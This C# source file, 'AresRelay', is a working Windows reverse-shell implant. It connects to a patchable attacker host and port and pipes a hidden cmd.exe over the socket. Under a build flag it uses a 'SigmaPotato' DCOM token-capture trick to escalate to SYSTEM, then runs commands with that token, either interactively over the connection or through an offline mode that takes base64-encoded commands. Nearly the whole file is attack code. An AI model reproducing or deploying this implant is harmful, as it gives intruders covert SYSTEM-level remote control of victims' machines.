using System;
using System.Diagnostics;
using System.IO;
using System.Net.Sockets;
using System.Runtime.InteropServices;
#if SYSTEM_RELAY
using System.Security.Principal;
using Microsoft.Win32.SafeHandles;
using NativeAPI;
using SharpToken;
#endif
using System.Text;
using System.Threading;
#if SYSTEM_RELAY
using System.Threading.Tasks;
#endif

internal static class AresRelay
{
    private static readonly byte[] Callback = new byte[]
    {
        0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5,
        0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5,
        0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5,
        0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5,
        0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5,
        0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5,
        0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5,
        0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5, 0xA5,
    };

    private static void Main(string[] args)
    {
#if SYSTEM_RELAY
        if (args.Length == 2 && args[0] == "--offline")
        {
            string result;
            TextWriter output = Console.Out;
            try
            {
                string command = Encoding.ASCII.GetString(
                    Convert.FromBase64String(args[1]));
                Console.SetOut(TextWriter.Null);
                result = R(command);
            }
            catch (Exception error)
            {
                result = "ARES_ERROR: " + error.Message;
            }
            finally
            {
                Console.SetOut(output);
            }
            Console.Write(result);
            if (result.StartsWith("ARES_ERROR:", StringComparison.Ordinal))
                Environment.ExitCode = 1;
            return;
        }
#endif
        if (args.Length != 0)
        {
            Console.Write("ARES_ERROR: invalid arguments");
            Environment.ExitCode = 2;
            return;
        }
        new Thread(Connect) { IsBackground = true }.Start();
    }

    private static void Connect()
    {
        int separator = Array.IndexOf(Callback, (byte)0);
        if (separator < 1)
            return;
        string host = Encoding.ASCII.GetString(Callback, 0, separator);
        string portText = Encoding.ASCII.GetString(
            Callback, separator + 1, Callback.Length - separator - 1).TrimEnd('\0');
        int port;
        if (!int.TryParse(portText, out port) || port < 1 || port > 65535)
            return;

        try
        {
            using (var client = new TcpClient(host, port))
            using (NetworkStream stream = client.GetStream())
            {
#if SYSTEM_RELAY
                WindowsIdentity identity = CaptureSystemIdentity();
                if (identity != null)
                {
                    using (identity)
                        RunWithToken(stream, identity.Token);
                    return;
                }
#endif
                RunAsWorker(stream);
            }
        }
        catch
        {
        }
    }

    private static void RunAsWorker(NetworkStream stream)
    {
        using (var process = new Process())
        {
            process.StartInfo.FileName = "cmd.exe";
            process.StartInfo.Arguments = "/q";
            process.StartInfo.UseShellExecute = false;
            process.StartInfo.RedirectStandardInput = true;
            process.StartInfo.RedirectStandardOutput = true;
            process.StartInfo.RedirectStandardError = true;
            process.StartInfo.CreateNoWindow = true;
            process.StartInfo.WorkingDirectory = Environment.GetFolderPath(
                Environment.SpecialFolder.System);
            process.Start();

            var stdout = new Thread(
                () => Copy(process.StandardOutput.BaseStream, stream)) { IsBackground = true };
            var stderr = new Thread(
                () => Copy(process.StandardError.BaseStream, stream)) { IsBackground = true };
            stdout.Start();
            stderr.Start();

            byte[] buffer = new byte[4096];
            int count;
            while ((count = stream.Read(buffer, 0, buffer.Length)) > 0)
            {
                string input = Encoding.UTF8.GetString(buffer, 0, count);
                process.StandardInput.Write(input);
                process.StandardInput.Flush();
            }
            if (!process.WaitForExit(3000) && !process.HasExited)
                process.Kill();
        }
    }

#if SYSTEM_RELAY
    // In-process entry point for consumers that cannot receive a callback.
    public static string R(string command)
    {
        if (String.IsNullOrEmpty(command) || command.Length > 64)
            return "ARES_ERROR: command must contain 1 to 64 characters";
        foreach (char character in command)
            if (character < 32 || character > 126)
                return "ARES_ERROR: command must contain printable ASCII only";

        string result = null;
        var worker = new Thread(() =>
        {
            try { result = RunOffline(command); }
            catch (Exception error)
            {
                result = "ARES_ERROR: SYSTEM relay failed: " + error.Message;
            }
        }) { IsBackground = true };
        worker.SetApartmentState(ApartmentState.MTA);
        worker.Start();
        return worker.Join(35000) ? result : "ARES_ERROR: SYSTEM relay timed out";
    }

    private static string RunOffline(string command)
    {
        var diagnostics = new StringWriter();
        using (WindowsIdentity identity = CaptureSystemIdentity(diagnostics))
        {
            if (identity == null || identity.User == null
                    || identity.User.Value != "S-1-5-18")
            {
                string detail = diagnostics.ToString().Trim();
                if (detail.Length > 1000)
                    detail = detail.Substring(0, 1000);
                return "ARES_ERROR: SYSTEM token capture failed: " + detail;
            }
            return RunOfflineCommand(identity.Token, command);
        }
    }

    private static string RunOfflineCommand(IntPtr token, string command)
    {
        IntPtr inputRead = IntPtr.Zero;
        IntPtr inputWrite = IntPtr.Zero;
        IntPtr outputRead = IntPtr.Zero;
        IntPtr outputWrite = IntPtr.Zero;
        var attributes = new SECURITY_ATTRIBUTES
        {
            nLength = Marshal.SizeOf(typeof(SECURITY_ATTRIBUTES)),
            bInheritHandle = true,
        };
        try
        {
            if (!NativeMethod.CreatePipe(out inputRead, out inputWrite, ref attributes, 4096)
                    || !NativeMethod.CreatePipe(
                        out outputRead, out outputWrite, ref attributes, 4096))
                return "ARES_ERROR: unable to create command pipes";
            NativeMethod.SetHandleInformation(
                inputWrite, NativeMethod.HANDLE_FLAG_INHERIT, 0);
            NativeMethod.SetHandleInformation(
                outputRead, NativeMethod.HANDLE_FLAG_INHERIT, 0);
            var startup = new STARTUPINFO
            {
                cb = Marshal.SizeOf(typeof(STARTUPINFO)),
                dwFlags = (int)NativeMethod.STARTF_USESTDHANDLES,
                hStdInput = inputRead,
                hStdOutput = outputWrite,
                hStdError = outputWrite,
            };
            PROCESS_INFORMATION process;
            if (!TokenUtils.CreateProcess(
                    token, "cmd.exe /d /s /c \"" + command + "\"", true,
                    (uint)ProcessCreateFlags.CREATE_NO_WINDOW, ref startup,
                    out process, null, 0))
                return "ARES_ERROR: unable to start SYSTEM command";

            NativeMethod.CloseHandle(process.hThread);
            NativeMethod.CloseHandle(inputRead);
            inputRead = IntPtr.Zero;
            NativeMethod.CloseHandle(inputWrite);
            inputWrite = IntPtr.Zero;
            NativeMethod.CloseHandle(outputWrite);
            outputWrite = IntPtr.Zero;

            try
            {
                using (var output = new FileStream(
                           new SafeFileHandle(outputRead, true), FileAccess.Read))
                using (var captured = new MemoryStream())
                {
                    outputRead = IntPtr.Zero;
                    bool truncated = false;
                    var reader = Task.Run(() =>
                    {
                        byte[] buffer = new byte[4096];
                        int count;
                        while ((count = output.Read(buffer, 0, buffer.Length)) > 0)
                        {
                            lock (captured)
                            {
                                int keep = (int)Math.Min(count, 65536 - captured.Length);
                                if (keep > 0)
                                    captured.Write(buffer, 0, keep);
                                if (keep != count)
                                    truncated = true;
                            }
                        }
                    });
                    uint waited = WaitForSingleObject(process.hProcess, 20000);
                    if (waited == 0x102)
                        TerminateProcess(process.hProcess, 1);
                    if (!reader.Wait(2000))
                        return "ARES_ERROR: command output did not close";
                    if (waited == 0x102)
                        return "ARES_ERROR: SYSTEM command timed out";
                    if (waited != 0)
                        return "ARES_ERROR: SYSTEM command wait failed";
                    lock (captured)
                    {
                        if (truncated)
                            return "ARES_ERROR: SYSTEM output exceeds 65536 bytes";
                        string text = Encoding.Default.GetString(captured.ToArray());
                        return "ARES_SYSTEM:" + text;
                    }
                }
            }
            finally
            {
                NativeMethod.CloseHandle(process.hProcess);
            }
        }
        catch (Exception error)
        {
            return "ARES_ERROR: SYSTEM command failed: " + error.Message;
        }
        finally
        {
            foreach (IntPtr handle in new[] { inputRead, inputWrite, outputRead, outputWrite })
                if (handle != IntPtr.Zero)
                    NativeMethod.CloseHandle(handle);
        }
    }

    [DllImport("kernel32.dll")]
    private static extern uint WaitForSingleObject(IntPtr handle, uint milliseconds);

    [DllImport("kernel32.dll")]
    private static extern bool TerminateProcess(IntPtr handle, uint exitCode);

    private static WindowsIdentity CaptureSystemIdentity(TextWriter diagnostics = null)
    {
        SigmaPotatoContext context = null;
        try
        {
            context = new SigmaPotatoContext(
                diagnostics ?? TextWriter.Null, Guid.NewGuid().ToString());
            context.HookRPC();
            context.Start();
            int triggerStatus = new SigmaPotatoUnmarshalTrigger(context).Trigger();
            if (diagnostics != null)
                diagnostics.WriteLine("DCOM trigger HRESULT: 0x" +
                                      triggerStatus.ToString("x8"));
            for (int attempt = 0; attempt < 50; attempt++)
            {
                WindowsIdentity identity = context.GetToken();
                if (identity != null)
                    return identity;
                Thread.Sleep(100);
            }
        }
        catch (Exception error)
        {
            if (diagnostics != null)
                diagnostics.WriteLine(error.GetType().Name + ": " + error.Message);
        }
        finally
        {
            if (context != null)
            {
                try { context.Restore(); } catch { }
                try { context.Stop(); } catch { }
            }
        }
        return null;
    }

    private static void RunWithToken(NetworkStream stream, IntPtr token)
    {
        IntPtr inputRead = IntPtr.Zero;
        IntPtr inputWrite = IntPtr.Zero;
        IntPtr outputRead = IntPtr.Zero;
        IntPtr outputWrite = IntPtr.Zero;
        var attributes = new SECURITY_ATTRIBUTES
        {
            nLength = Marshal.SizeOf(typeof(SECURITY_ATTRIBUTES)),
            bInheritHandle = true,
        };
        if (!NativeMethod.CreatePipe(out inputRead, out inputWrite, ref attributes, 4096)
                || !NativeMethod.CreatePipe(
                    out outputRead, out outputWrite, ref attributes, 4096))
            return;

        try
        {
            NativeMethod.SetHandleInformation(
                inputWrite, NativeMethod.HANDLE_FLAG_INHERIT, 0);
            NativeMethod.SetHandleInformation(
                outputRead, NativeMethod.HANDLE_FLAG_INHERIT, 0);
            var startup = new STARTUPINFO
            {
                cb = Marshal.SizeOf(typeof(STARTUPINFO)),
                dwFlags = (int)NativeMethod.STARTF_USESTDHANDLES,
                hStdInput = inputRead,
                hStdOutput = outputWrite,
                hStdError = outputWrite,
            };
            PROCESS_INFORMATION process;
            if (!TokenUtils.CreateProcess(
                    token, "cmd.exe /q", true,
                    (uint)ProcessCreateFlags.CREATE_NO_WINDOW, ref startup,
                    out process, null, 0))
                return;
            NativeMethod.CloseHandle(process.hThread);
            NativeMethod.CloseHandle(process.hProcess);
            NativeMethod.CloseHandle(inputRead);
            inputRead = IntPtr.Zero;
            NativeMethod.CloseHandle(outputWrite);
            outputWrite = IntPtr.Zero;

            using (var input = new FileStream(
                       new SafeFileHandle(inputWrite, true), FileAccess.Write))
            using (var output = new FileStream(
                       new SafeFileHandle(outputRead, true), FileAccess.Read))
            {
                inputWrite = IntPtr.Zero;
                outputRead = IntPtr.Zero;
                new Thread(() => Copy(output, stream)) { IsBackground = true }.Start();
                byte[] buffer = new byte[4096];
                int count;
                while ((count = stream.Read(buffer, 0, buffer.Length)) > 0)
                {
                    input.Write(buffer, 0, count);
                    input.Flush();
                }
            }
        }
        finally
        {
            foreach (IntPtr handle in new[] { inputRead, inputWrite, outputRead, outputWrite })
                if (handle != IntPtr.Zero)
                    NativeMethod.CloseHandle(handle);
        }
    }
#endif

    private static void Copy(Stream source, Stream destination)
    {
        byte[] buffer = new byte[4096];
        int count;
        while ((count = source.Read(buffer, 0, buffer.Length)) > 0)
        {
            lock (destination)
            {
                destination.Write(buffer, 0, count);
                destination.Flush();
            }
        }
    }
}
